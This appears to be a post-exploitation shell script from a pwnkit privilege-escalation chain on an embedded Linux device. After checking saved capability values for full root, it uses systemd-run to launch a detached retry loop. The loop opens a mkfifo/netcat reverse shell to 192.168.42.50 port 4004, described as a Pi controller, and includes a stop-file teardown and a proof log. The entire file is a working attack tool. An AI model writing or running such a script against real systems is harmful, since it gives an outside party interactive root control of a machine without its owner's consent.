#!/bin/sh
# pivot-channel.sh — pwnkit /tmp/.pkroot payload. Stands up the persistent UPTIME root-channel (user priority 2):
# guard on full caps (from the validation fire's fc_caps.txt on persistent /var) → systemd-run a
# TRANSIENT full-caps reverse shell to Pi:4004. No /etc, no boot unit, no authorized_keys; gone on
# reboot; teardown via /tmp/.fcstop. Harvest already on /var — no fc_payload re-run needed. Logs to
# /tmp/pk_proof.txt so the driver sees the launch result; then exits (systemd-run detached the loop).
set -u
P=/tmp/pk_proof.txt; echo "=== root-channel launch $(date 2>/dev/null) ===" > "$P"; chmod 666 "$P" 2>/dev/null
rm -f /tmp/.fcstop 2>/dev/null
CE=$(awk -F: '/CapEff/{gsub(/[ \t]/,"",$2);print $2}' /var/opt/swmp/mbtk/fc/fc_caps.txt 2>/dev/null)
echo "fc_caps CapEff=[$CE]" >> "$P"
case "$CE" in ''|*[!0-9a-fA-F]*) CE="" ;; esac   # must be pure hex, or `$(( 0x$CE … ))` aborts the script
if [ -n "$CE" ] && [ $(( 0x$CE & 0x100000002 )) -eq $(( 0x100000002 )) ]; then
  echo "[root-channel] FULL CAPS confirmed (CapEff=$CE) -> standing up transient uptime channel to Pi:4004" >> "$P"
  systemd-run --unit=root-channel sh -c 'while [ ! -f /tmp/.fcstop ]; do rm -f /tmp/.fcf; mkfifo /tmp/.fcf; cat /tmp/.fcf | /bin/sh -i 2>&1 | nc 192.168.42.50 4004 > /tmp/.fcf; sleep 5; done' >> "$P" 2>&1 \
    || systemd-run sh -c 'while [ ! -f /tmp/.fcstop ]; do rm -f /tmp/.fcf; mkfifo /tmp/.fcf; cat /tmp/.fcf | /bin/sh -i 2>&1 | nc 192.168.42.50 4004 > /tmp/.fcf; sleep 5; done' >> "$P" 2>&1
  echo "[root-channel] systemd-run rc=$? — channel dialing Pi:4004 (retry loop); Pi controller catches it" >> "$P"
else
  echo "[root-channel] full caps NOT confirmed (CapEff=$CE) — NOT launching (fall back to non-persistent bind)" >> "$P"
fi
echo ROOTCHAN_DONE
